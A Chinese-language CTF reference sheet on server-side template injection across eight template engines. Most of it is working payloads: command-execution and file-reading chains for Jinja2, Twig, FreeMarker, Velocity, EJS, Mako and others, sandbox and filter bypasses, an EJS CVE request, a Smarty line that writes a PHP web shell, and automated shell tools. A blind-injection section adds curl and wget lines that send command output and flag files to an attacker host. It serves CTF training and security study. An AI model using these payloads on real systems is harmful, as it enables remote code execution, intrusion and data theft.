---
title: "CTF Web - SSTI 模板注入深度利用"
categories:
  - web
topics:
  - "SSTI"
  - "Jinja2"
  - "Twig"
  - "Freemarker"
  - "沙箱绕过"
  - "模板引擎指纹"
signals:
  - "{{7*7}}"
  - "render_template_string"
  - "SSTI"
  - "模板注入"
  - "${7*7}"
  - "Twig"
load_when: "题目把用户输入渲染进模板、出现 {{ }} 或 ${ } 被求值、或报模板语法错误时。"
---
# CTF Web — SSTI 模板注入深度利用

> **适用版本**: Jinja2 2.x–3.x, Twig 1.x–3.x, FreeMarker 2.3.x, Velocity 1.7/2.x, Smarty 3/4, Handlebars 4.x, EJS 3.x, Mako 1.x
> **最后更新**: 2026-11-28
> **覆盖**: 八种引擎指纹与利用链, Jinja2 沙箱绕过, 盲 SSTI, 过滤字符构造, SSTI 到 RCE 与文件读取
> **参考**: PortSwigger SSTI, OWASP WSTG 11.17, OWASP Cheat Sheet, PayloadsAllTheThings

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [模板引擎指纹表](#模板引擎指纹表)
  - [Jinja2 利用链](#jinja2-利用链)
  - [Jinja2 沙箱绕过](#jinja2-沙箱绕过)
  - [Twig 利用链](#twig-利用链)
  - [Freemarker 利用链](#freemarker-利用链)
  - [Velocity 与 Smarty](#velocity-与-smarty)
  - [Handlebars 与 EJS 与 Mako](#handlebars-与-ejs-与-mako)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：定位注入点](#step-1定位注入点)
  - [Step 2：判定引擎](#step-2判定引擎)
  - [Step 3：构造读取链](#step-3构造读取链)
  - [Step 4：升级到命令执行](#step-4升级到命令执行)
  - [Step 5：无回显处理](#step-5无回显处理)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

SSTI 的入口不是「参数回显」，而是「参数被当成模板源码解析」。典型场景：`?name={{7*7}}` 页面返回 `49`；个人签名、邮件模板、报表模板、错误页把用户输入拼进 `render_template_string()`、Twig `createTemplate()`、FreeMarker `Template` 构造器。

先做三件事，顺序不能反：

1. **排除前端模板**：浏览器里 `{{7*7}}` 变成 49 可能是 Vue/Angular 在客户端求值。用 `curl` 直接看原始响应，或禁用 JS 再访问。
2. **找可控点**：URL 参数、POST 字段、Cookie、文件名（上传后回显）、错误信息里的用户名。
3. **确认服务端求值**：发一个只有服务端引擎才认的 payload，比如 `{{7*'7'}}`（Jinja2 得 `7777777`，Twig 得 `49`），或 `${{<%[%'"}}%\` 看是否抛模板异常。

PortSwigger 的通用探针 `${{<%[%'"}}%\` 一次覆盖多种定界符，出现 500/模板报错就说明输入进入了模板解析器。

### 通用探针与响应判读

| 探针 | 返回 | 结论 |
|------|------|------|
| `{{7*7}}` | `49` | 服务端 `{{ }}` 引擎（Jinja2/Twig/Nunjucks） |
| `{{7*'7'}}` | `7777777` | Jinja2 |
| `{{7*'7'}}` | `49` | Twig（`'7'` 被转数字） |
| `${7*7}` | `49` | FreeMarker / Velocity（Tools）/ Mako |
| `${"a"?upper_case}` | `A` | FreeMarker（`?builtin` 语法） |
| `#{7*7}` | `49` | Ruby ERB / 部分 Ruby 模板 |
| `<%= 7*7 %>` | `49` | EJS / ERB |
| `{7*7}` | `49` | Smarty |
| `[[${7*7}]]` | `49` | Thymeleaf |
| `@(7*7)` | `49` | ASP.NET Razor |

> 若 `{{7*7}}` 原样输出，别急着放弃：可能是 `{% raw %}` 包裹、输出被 HTML 转义（`{{7*7}}` 变 `49` 就不算转义），或参数经过了 `str.format` 之类的二次处理。

---

## 核心知识点

### 模板引擎指纹表

| 引擎 | 语言 | 定界符 | 快速指纹 | 典型危险 API |
|------|------|--------|----------|--------------|
| Jinja2 | Python | `{{ }}` `{% %}` | `{{7*'7'}}`→7777777 | `render_template_string`、`from_string` |
| Twig | PHP | `{{ }}` `{% %}` | `{{7*'7'}}`→49；`{{_self.env}}` | `createTemplate`、`template_from_string` |
| FreeMarker | Java | `${ }` `<# >` | `${"a"?upper_case}`→A | `Template` 构造、`?interpret` |
| Velocity | Java | `${ }` `#set` | `#set($x=7*7)$x`→49 | `Velocity.evaluate` |
| Smarty | PHP | `{ }` | `{$smarty.version}` | `{php}`、`{Smarty_Internal_Write_File}` |
| Handlebars | JS | `{{ }}` | `{{#each}}` 可用、`{{7*7}}` 报错 | `compile` + 未过滤 helper |
| EJS | JS | `<%= %>` | `<%= 7*7 %>`→49 | `res.render(view, req.query)` |
| Mako | Python | `${ }` `<% %>` | `${7*7}`→49、`<% %>` 可执行 | `Template(...).render()` |

判定技巧：先看报错语言（`jinja2.exceptions`、`Twig\Error\SyntaxError`、`freemarker.core.ParseException`、`org.apache.velocity`），再看 `Server`/`X-Powered-By`，最后才靠行为差异。报错信息是最快的指纹，CTF 题目常故意开 `debug=True`。

### Jinja2 利用链

Jinja2 的核心是「从任意对象爬到 `__globals__`，再从 globals 里拿 `os` 或 `__builtins__`」。

```jinja2
{{ 7*7 }}                                      {# 49，确认求值 #}
{{ config }}                                   {# Flask Config，常直接泄露 SECRET_KEY #}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ url_for.__globals__['os'].popen('id').read() }}
{{ get_flashed_messages.__globals__.__builtins__.open('/flag').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

没有 Flask 全局对象时，从类型系统往上爬：

```jinja2
{{ ''.__class__.__mro__ }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{# 找到 subprocess.Popen 的下标 i，再： #}
{{ ''.__class__.__mro__[1].__subclasses__()[i]('id',shell=True,stdout=-1).communicate() }}
```

`__subclasses__()` 的下标随 Python 版本与已加载模块变化，写死 400+ 的 payload 在别的环境会失效。稳妥做法是先输出全部类名定位：

```jinja2
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{{ loop.index0 }}:{{ c.__name__ }}
{% endfor %}
```

### Jinja2 沙箱绕过

`SandboxedEnvironment` 会拦截 `__` 开头的属性和 `__subclasses__` 等调用。绕过思路不是「破解沙箱」，而是找沙箱允许的入口对象，再从它的属性走到危险函数——沙箱只检查属性名，不检查属性值可达的整条链。

| 过滤 | 绕过手法 | 示例 |
|------|----------|------|
| 禁 `.` | `\|attr()` 过滤器 | `{{ ''\|attr('__class__')\|attr('__mro__')\|attr('__getitem__')(1) }}` |
| 禁 `_` | 十六进制/字符串拼接 | `{{ ''\|attr('\x5f\x5fclass\x5f\x5f') }}` |
| 禁 `[]` | `__getitem__` | `{{ ''\|attr('__class__')\|attr('__getitem__')('__mro__') }}` |
| 禁引号 | 从 `request.args` 取值 | `{{ ''\|attr(request.args.a) }}` |
| 禁 `{{ }}` | `{% print %}` / `{% if %}` | `{% print(config) %}` |
| 禁 `__class__` 关键字 | `\|join` 拼串 | `{{ ['__clas','s__']\|join }}` |
| 禁 `os` | 从 `__builtins__` 取 `__import__` | `{{ cycler.__init__.__globals__.__builtins__['__import__'] ('os') }}` |
| 长度限制 | 分步赋值 | `{% set a=request.args.a %}{{ a\|attr('__globals__') }}` |

常用完整链（无点号、无下划线字面量）：

```jinja2
{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')() }}
```

沙箱的另一类绕过来自「上下文里本来就有的危险对象」：Flask 的 `config`、`request`、`g`、`session`，或应用自己塞进模板的 `db`、`os`、`pickle`。先枚举 `{{ self.__dict__ }}`、`{{ config.items() }}`，往往比爬 `__subclasses__` 更快。

### Twig 利用链

Twig 1.x 有 `_self.env`，可以直接注册并调用任意 PHP 函数：

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

Twig 2/3 移除了 `registerUndefinedFilterCallback` 的默认可用性，但 `map`/`filter`/`sort` 接受回调：

```twig
{{['id']|map('system')|join}}
{{['id']|filter('system')}}
{{['cat /flag']|map('passthru')|join}}
```

文件读取与信息泄露：

```twig
{{'/etc/passwd'|file_excerpt(1,30)}}
{{_self.env.enableDebug()}}{{_self.env.enableAutoReload()}}
{{dump(app.request)}}
```

Twig 的沙箱（`SecurityPolicy`）会限制可用标签、过滤器与函数；若题目开了 sandbox，优先找应用注册的自定义 filter/function，它们通常不在白名单校验范围内，却能直接调用 `system`。

### Freemarker 利用链

FreeMarker 的 `?new` 内建可以实例化任意类，前提是 `new_builtin_class_resolver` 不是 `ALLOWS_NOTHING_RESOLVER`（默认的 `SAFER_RESOLVER` 会拦 `Execute`，但很多 CTF 应用改成了 `UNRESTRICTED_RESOLVER`）：

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
[#assign ex="freemarker.template.utility.Execute"?new()]${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
```

其他链：

```freemarker
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","id").start()}
<#assign value="freemarker.template.utility.JythonRuntime"?new()><@value>import os;os.system("id")</@value>
```

`?api` 需要 `api_builtin_enabled=true`：

```freemarker
${"freemarker.template.utility.Execute"?new()("id")}
${"".getClass().forName("java.lang.Runtime").getRuntime().exec("id")}
```

`?interpret` 与 `?eval` 也能把字符串当模板执行，常用于二次注入：

```freemarker
<#assign s="1+1">${s?eval}
<#assign s="<#assign ex=\"freemarker.template.utility.Execute\"?new()>">${s?interpret}
```

### Velocity 与 Smarty

Velocity 的利用依赖能否拿到 `Class` 对象：

```velocity
#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($ex=$rt.getRuntime().exec('id'))
$ex.waitFor()
```

Velocity Tools 存在时更短：

```velocity
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
#set($e="e")$e.getClass().forName("java.lang.Runtime").getRuntime().exec("id")
```

Smarty 3/4 已移除 `{php}`，但静态方法调用仍可用（需模板未开启安全策略）：

```smarty
{$smarty.version}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET[c]);?>",self::clearConfig())}
{system('id')}
```

Smarty 2 直接写 PHP 标签：

```smarty
{php}system('id');{/php}
```

### Handlebars 与 EJS 与 Mako

Handlebars 是 logic-less 模板，`{{7*7}}` 不会求值。RCE 路径有两条：原型污染（`__proto__` 进入编译上下文）与「对象链到 `Function` 构造器」。后者依赖版本，通用思路是从 `this` 或字符串的 `constructor` 爬到 `Function`：

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id')"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

旧版本更常见的入口是原型污染：`Object.prototype` 被写入 `outputFunctionName`、`escapeFunction` 之类的选项，再由 Handlebars 编译时拼接进 `new Function`。

EJS 直接执行 JS，最简单：

```ejs
<%= 7*7 %>
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%= require('fs').readFileSync('/flag') %>
```

Express 把整个 `req.query` 传给 `res.render` 时，可污染 EJS 选项（CVE-2022-29078，EJS < 3.1.7）：

```http
POST /page?settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('id');s HTTP/1.1
Host: t
Content-Type: application/x-www-form-urlencoded

x=1
```

Mako 的 Python 代码块直接执行：

```mako
${7*7}
<%import os %>${os.popen('id').read()}
${self.module.cache.util.os.popen('id').read()}
${__import__('os').popen('id').read()}
```

---

## 攻击链与解题流程

### Step 1：定位注入点

```bash
# 三个位置都试：query、body、cookie
curl -s "http://t/?name={{7*7}}" | grep -o "49" | head -1
curl -s -X POST "http://t/" -d 'name={{7*7}}' | grep -o "49" | head -1
curl -s "http://t/" -H 'Cookie: name={{7*7}}' | grep -o "49" | head -1
```

参数被 `urlencode` 后 `{` `}` 仍可用；若被过滤，改用 `%7b%7b7*7%7d%7d` 或换 `{% print(7*7) %}`。

### Step 2：判定引擎

```bash
for p in '{{7*7}}' '{{7*"7"}}' '${7*7}' '#{7*7}' '<%= 7*7 %>' '{7*7}' '[[${7*7}]]'; do
  printf '%-14s ' "$p"
  curl -s --get --data-urlencode "name=$p" "http://t/" | tr -d '\n' | head -c 120; echo
done
```

按 `49` / `7777777` / `A` / 报错文本对号入座，得到引擎后直接跳到对应章节。

### Step 3：构造读取链

先读配置和文件，别急着命令执行——很多题目 flag 就在 `/flag` 或环境变量里：

```jinja2
{{ config }}
{{ config.items() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ get_flashed_messages.__globals__.__builtins__.open('/flag').read() }}
{{ cycler.__init__.__globals__.__builtins__.__import__('os').environ }}
```

`config` 泄露 `SECRET_KEY` 时，可以转去伪造 Flask session，比 RCE 更稳。

### Step 4：升级到命令执行

```jinja2
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('cat /flag').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('ls /').read() }}
```

命令含空格被过滤时：`cat${IFS}/flag`、`cat</flag`、`$(printf '\x63\x61\x74') /flag`。

### Step 5：无回显处理

页面不回显结果时，把数据编码进可控通道：

```jinja2
{# 时间盲：命中则 sleep #}
{{ cycler.__init__.__globals__.os.popen('sleep 5').read() }}
{% if config.__class__.__init__.__globals__['os'].popen('grep -q ctf /flag && sleep 5').read() %}{% endif %}

{# 外带：DNS/HTTP #}
{{ cycler.__init__.__globals__.os.popen('curl http://x.attacker.com/$(id|base64 -w0)').read() }}
{{ cycler.__init__.__globals__.os.popen('wget -qO- http://x.attacker.com/`cat /flag|base64 -w0`').read() }}
```

外带前先确认容器能出网（`curl -s http://attacker.com` 打自己的日志），不能出网就退回时间盲注，按字符二分。

---

## 常见变体与绕过

### 定界符与语法变体

| 场景 | 可用 payload |
|------|--------------|
| `{{ }}` 被过滤 | `{% print(7*7) %}`、`{% if 1 %}{% endif %}`、`{# #}` 注释探测 |
| 单行截断 | `{{ 'a' ~ 'b' }}`（Twig/Jinja 都支持 `~` 拼接） |
| 输出被转义 | 用 `\|safe`、`{% autoescape false %}`，或把结果放进 `<title>` 之外的上下文 |
| 只允许表达式 | `{{ [].__class__.__base__.__subclasses__() }}` 不需要语句块 |

### 关键字过滤

```jinja2
{# 禁用 class/mro/globals 等字面量：拆字符串 #}
{{ ''|attr('__clas'+'s__') }}
{{ ''|attr(request.args.a) }}                       {# ?a=__class__ #}
{{ ''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1) }}

{# 禁用下划线：\x5f 十六进制 #}
{{ ''|attr('\x5f\x5fclass\x5f\x5f') }}

{# 禁用点号与方括号：attr 链 #}
{{ ''|attr('__class__')|attr('__base__')|attr('__subclasses__')() }}
```

Twig 被过滤 `_self` 时，改用 `{{ app.request.server.get('PATH') }}` 之类从全局变量入手；EJS 被过滤 `require` 时用 `process.mainModule.require`、`global.process.binding('spawn_sync')`。

### WAF 层面

- 单引号/双引号被拦：Jinja2 用 `request.args`，Twig 用 `{{['id']|map('sys'+'tem')|join}}`。
- `{{` 被拦：HTTP 参数污染拆成两半，或 `Content-Type: application/json` 走不同解析分支。
- 长度限制：把长链拆成 `{% set %}` 多步，或写文件后二次包含。
- 输出侧过滤 `flag` 关键字：`cat /f*`、`cat /fla?`、`grep -r ctf /`、把结果 base64 后带出。

---

## 工具与脚本模板

### tplmap 与 SSTImap

```bash
# tplmap：自动识别引擎并尝试 RCE
python2 tplmap.py -u "http://t/?name=*" --os-shell
python2 tplmap.py -u "http://t/?name=*" -e jinja2 --level 5

# SSTImap：tplmap 的维护分支，支持更多引擎
python3 sstimap.py -u "http://t/?name=*" -e jinja2
python3 sstimap.py -u "http://t/?name=*" --os-cmd "id"
python3 sstimap.py -u "http://t/?name=*" -e jinja2 -r req.txt
```

### 手工验证脚本

```python
import requests, sys

URL = "http://t/"
PARAM = "name"

PROBES = {
    "jinja2_or_twig": "{{7*7}}",
    "jinja2": "{{7*'7'}}",
    "freemarker": '${"a"?upper_case}',
    "ejs": "<%= 7*7 %>",
    "smarty": "{7*7}",
    "thymeleaf": "[[${7*7}]]",
}

for name, payload in PROBES.items():
    r = requests.get(URL, params={PARAM: payload}, timeout=10)
    body = r.text
    print(f"[{name}] status={r.status_code} payload={payload}")
    print("  hit49:", "49" in body, "| hit7777777:", "7777777" in body,
          "| len:", len(body))
```

### 沙箱探测清单

```jinja2
{{ ''.__class__ }}                      {# 被拦 → 有沙箱或 WAF #}
{{ self.__dict__ }}                     {# 看上下文对象 #}
{{ config.items() }}                    {# 看配置泄露 #}
{{ [].__class__.__mro__ }}              {# 空列表的类层次 #}
```

逐个发，记录哪一步开始报 `SecurityError: access to attribute ... is unsafe`，那一步就是沙箱边界，绕行方向是换入口对象（`request`、`self`、`cycler`、应用自定义 global）。

---

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| `{{7*7}}` 输出 `49` 但 RCE 链报错 | 引擎被沙箱化，或 `config` 不是 Flask Config | 换 `self`/`request`/`cycler` 入口，先枚举上下文 |
| `{{7*7}}` 原样输出 | 前端模板或参数未被渲染 | 用 `{{7*'7'}}` 区分；看服务端原始响应 |
| `__subclasses__` payload 失效 | 下标随环境变化 | 先 dump 全部类名再定位 `subprocess.Popen` |
| Twig payload 无输出 | Twig 2/3 无 `registerUndefinedFilterCallback` | 改 `\|map('system')` |
| Freemarker `?new` 报错 | 默认 `SAFER_RESOLVER` 拦住 `Execute` | 找 `?api`、`?interpret` 或应用自注册类 |
| EJS 注入无效 | 只渲染文件、未把 query 传入 `res.render` | 找 `settings[view options]` 入口 |
| 执行成功但读不到 flag | 命令在受限 shell、flag 在别的路径 | `ls -la /`、`env`、`find / -name '*flag*'` |
| 中文输出乱码 | 模板引擎默认编码非 UTF-8 | `base64` 后带出，本地解码 |

验证顺序：`7*7` 证明求值 → `config`/`__class__` 证明可达对象 → 读 `/etc/passwd` 证明文件可读 → 最后才 RCE。每一步都保留原始响应，避免把「沙箱拦截」误判为「payload 语法错」。

---

## 进阶方向

- 模板继承链：`{% extends %}`、`{% include %}` 配合文件包含读取任意模板，或用 `{% include '/flag' %}` 直接回显文件。
- 二次渲染：输入先存库、后在管理后台渲染，属于存储型 SSTI，盲打时要靠管理员触发的时序。
- 与反序列化组合：模板上下文里出现 `pickle`、`yaml`、`ObjectInputStream` 时，SSTI 只是入口，真正的利用在反序列化。
- 客户端模板注入（CSTI）：Vue/Angular 的 `{{ }}` 在浏览器求值，配合 CSP 绕过可打 XSS，与 SSTI 是两条线。
- 模板引擎版本指纹：Jinja2 的 `cycler` 存在与否、Twig 的 `_self.env` 方法集、FreeMarker 的 `?api` 开关，都能反推版本。

---

## 参考来源

- [PortSwigger — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) — 访问于 2026-11-28
- [PortSwigger — Exploiting server-side template injection](https://portswigger.net/web-security/server-side-template-injection/exploiting) — 访问于 2026-11-28
- [PortSwigger Research — Server-Side Template Injection](https://portswigger.net/research/server-side-template-injection) — 访问于 2026-11-28
- [OWASP WSTG — Testing for Server-side Template Injection](https://wstg.owasp.org/latest/11-Injection/17-Server-side_Template_Injection/) — 访问于 2026-11-28
- [OWASP Cheat Sheet — SSTI Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Template_Injection_Prevention_Cheat_Sheet.html) — 访问于 2026-11-28
- [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection) — 访问于 2026-11-28
- [Jinja2 — Sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/) — 访问于 2026-11-28
- [Twig — Sandbox](https://twig.symfony.com/doc/3.x/sandbox.html) — 访问于 2026-11-28
- [Apache FreeMarker FAQ — Uploaded templates](https://freemarker.apache.org/docs/app_faq.html#faq_template_uploading_security) — 访问于 2026-11-28
- [GitHub Advisory — EJS CVE-2022-29078](https://github.com/advisories/GHSA-phwq-j96m-2c2q) — 访问于 2026-11-28
